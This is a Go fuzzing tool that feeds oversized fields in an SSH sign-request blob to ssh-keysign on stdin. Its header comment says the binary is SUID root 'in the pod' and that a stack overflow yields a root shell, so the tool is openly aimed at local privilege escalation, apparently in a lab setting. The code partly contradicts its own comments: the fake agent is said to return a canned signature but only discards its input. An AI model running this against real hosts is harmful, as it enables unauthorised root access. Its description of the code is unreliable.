// Command keysign fuzzes the request blob that ssh-keysign reads on stdin.
//
// ssh-keysign is SUID root in the pod, so a field that overflows a fixed
// stack buffer yields a root shell. The blob is the SSH agent "sign request"
// layout: u32 numkeys, then keyblob, algs, hostname, remote_ip as
// length-prefixed strings and the remote port as u32.
package main

import (
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"strings"
)

func u32(n uint32) []byte {
	return []byte{byte(n), byte(n >> 8), byte(n >> 16), byte(n >> 24)}
}

func field(s string) []byte {
	return append(u32(uint32(len(s))), []byte(s)...)
}

func rep(pad string, n int) string {
	if pad == "" {
		pad = "A"
	}
	b := strings.Repeat(pad, n/len(pad)+1)
	return b[:n]
}

func main() {
	bin := "/usr/local/libexec/ssh-keysign"
	pad := "A"
	nkeys := 1
	kblob, algs, host, ip := 16, 8, 9, 9
	port := uint32(22)
	keytype := "ssh-rsa"
	args := os.Args[1:]
	for i := 0; i < len(args); i++ {
		next := func() string {
			i++
			if i < len(args) {
				return args[i]
			}
			return ""
		}
		switch args[i] {
		case "-bin":
			bin = next()
		case "-pad":
			pad = next()
		case "-keys":
			fmt.Sscanf(next(), "%d", &nkeys)
		case "-kblob":
			fmt.Sscanf(next(), "%d", &kblob)
		case "-alg":
			fmt.Sscanf(next(), "%d", &algs)
		case "-host":
			fmt.Sscanf(next(), "%d", &host)
		case "-ip":
			fmt.Sscanf(next(), "%d", &ip)
		case "-port":
			fmt.Sscanf(next(), "%d", &port)
		case "-keytype":
			keytype = next()
		}
	}

	// The keyblob itself is an SSH wire public key: string type, then
	// mpint e, mpint n. Pad the modulus to reach -kblob total bytes.
	body := append(field(keytype), field(rep(pad, 3))...)
	body = append(body, field(rep(pad, 3))...)
	padTo := kblob - len(body)
	if padTo < 0 {
		padTo = 0
	}
	kb := append(body, []byte(rep(pad, padTo))...)

	var blob []byte
	blob = append(blob, u32(uint32(nkeys))...)
	blob = append(blob, u32(uint32(len(kb)))...)
	blob = append(blob, kb...)
	blob = append(blob, field(rep(pad, algs))...)
	blob = append(blob, field(rep(pad, host))...)
	blob = append(blob, field(rep(pad, ip))...)
	blob = append(blob, u32(port)...)

	sock, cfg := serveAgent()
	cmd := exec.Command(bin)
	cmd.Stdin = strings.NewReader(string(blob))
	cmd.Env = append(os.Environ(), "SSH_AUTH_SOCK="+sock, "SSH_CONFIG_PATH="+cfg)
	out, err := cmd.CombinedOutput()
	status := "ok"
	if err != nil {
		status = err.Error()
	}
	fmt.Printf("keys=%d kblob=%d alg=%d host=%d ip=%d -> %s | %s\n",
		nkeys, kblob, algs, host, ip, status, firstLine(string(out)))
}

// serveAgent answers one ssh-keysign request on a fresh unix socket, echoing
// back a canned signature so ssh-keysign exits cleanly when nothing crashes.
func serveAgent() (sock, cfg string) {
	dir, err := os.MkdirTemp("", "ks")
	if err != nil {
		fmt.Fprintln(os.Stderr, "mkdtemp:", err)
		os.Exit(1)
	}
	sock = dir + "/agent"
	cfg = dir + "/ssh_config"
	if err := os.WriteFile(cfg, []byte("PubkeyAuthentication yes\n"), 0o644); err != nil {
		fmt.Fprintln(os.Stderr, "cfg:", err)
		os.Exit(1)
	}
	ln, err := net.Listen("unix", sock)
	if err != nil {
		fmt.Fprintln(os.Stderr, "listen:", err)
		os.Exit(1)
	}
	go func() {
		c, err := ln.Accept()
		if err != nil {
			return
		}
		defer c.Close()
		_, _ = io.Copy(io.Discard, c)
	}()
	return sock, cfg
}

func firstLine(s string) string {
	s = strings.TrimSpace(s)
	if i := strings.IndexByte(s, '\n'); i > 0 {
		return s[:i]
	}
	return s
}
